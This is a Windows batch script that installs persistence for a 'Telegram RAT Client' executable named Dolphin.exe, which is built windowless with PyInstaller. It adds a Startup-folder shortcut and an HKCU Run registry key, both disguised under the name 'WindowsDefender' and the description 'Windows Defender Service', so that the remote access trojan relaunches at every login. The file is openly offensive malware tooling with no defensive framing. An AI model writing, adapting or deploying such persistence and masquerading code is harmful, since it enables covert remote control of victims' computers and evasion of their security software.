@echo off
REM Telegram RAT Client - Auto-start installer
REM Adds Dolphin.exe to Windows startup

echo ========================================
echo   Telegram RAT - Auto-start Installer
echo ========================================
echo.

REM Get current directory
set "CURRENT_DIR=%~dp0"
set "EXE_PATH=%CURRENT_DIR%dist\Dolphin.exe"

REM Check if Dolphin.exe exists
if not exist "%EXE_PATH%" (
    echo [ERROR] Dolphin.exe not found at: %EXE_PATH%
    echo.
    echo Please build Dolphin.exe first:
    echo   python -m PyInstaller --onefile --noconsole --icon=NONE --name=Dolphin client.py
    pause
    exit /b 1
)

echo [1/3] Creating startup shortcut...

REM Create shortcut in Startup folder
set "STARTUP_FOLDER=%APPDATA%\Microsoft\Windows\Start Menu\Programs\Startup"
set "SHORTCUT_PATH=%STARTUP_FOLDER%\WindowsDefender.lnk"

REM Use PowerShell to create shortcut
powershell -Command "$WshShell = New-Object -ComObject WScript.Shell; $Shortcut = $WshShell.CreateShortcut('%SHORTCUT_PATH%'); $Shortcut.TargetPath = '%EXE_PATH%'; $Shortcut.WorkingDirectory = '%CURRENT_DIR%dist'; $Shortcut.Description = 'Windows Defender Service'; $Shortcut.Save()"

if exist "%SHORTCUT_PATH%" (
    echo [OK] Startup shortcut created
) else (
    echo [ERROR] Failed to create shortcut
    pause
    exit /b 1
)

echo.
echo [2/3] Adding to Registry (alternative method)...

REM Add to registry (backup method)
reg add "HKCU\Software\Microsoft\Windows\CurrentVersion\Run" /v "WindowsDefender" /t REG_SZ /d "\"%EXE_PATH%\"" /f >nul 2>&1

if %errorlevel% equ 0 (
    echo [OK] Registry entry added
) else (
    echo [WARNING] Registry entry failed (may need admin rights)
)

echo.
echo [3/3] Testing...

REM Test if executable runs
echo Starting Dolphin.exe for 5 seconds to test...
start "" "%EXE_PATH%"
timeout /t 5 /nobreak >nul
taskkill /F /IM Dolphin.exe >nul 2>&1

echo [OK] Test complete

echo.
echo ========================================
echo   Installation Complete!
echo ========================================
echo.
echo Auto-start methods installed:
echo   1. Startup folder: %SHORTCUT_PATH%
echo   2. Registry: HKCU\Software\Microsoft\Windows\CurrentVersion\Run
echo.
echo Dolphin.exe will start automatically on next Windows login.
echo.
echo To uninstall auto-start, run: uninstall_autostart.bat
echo.
pause
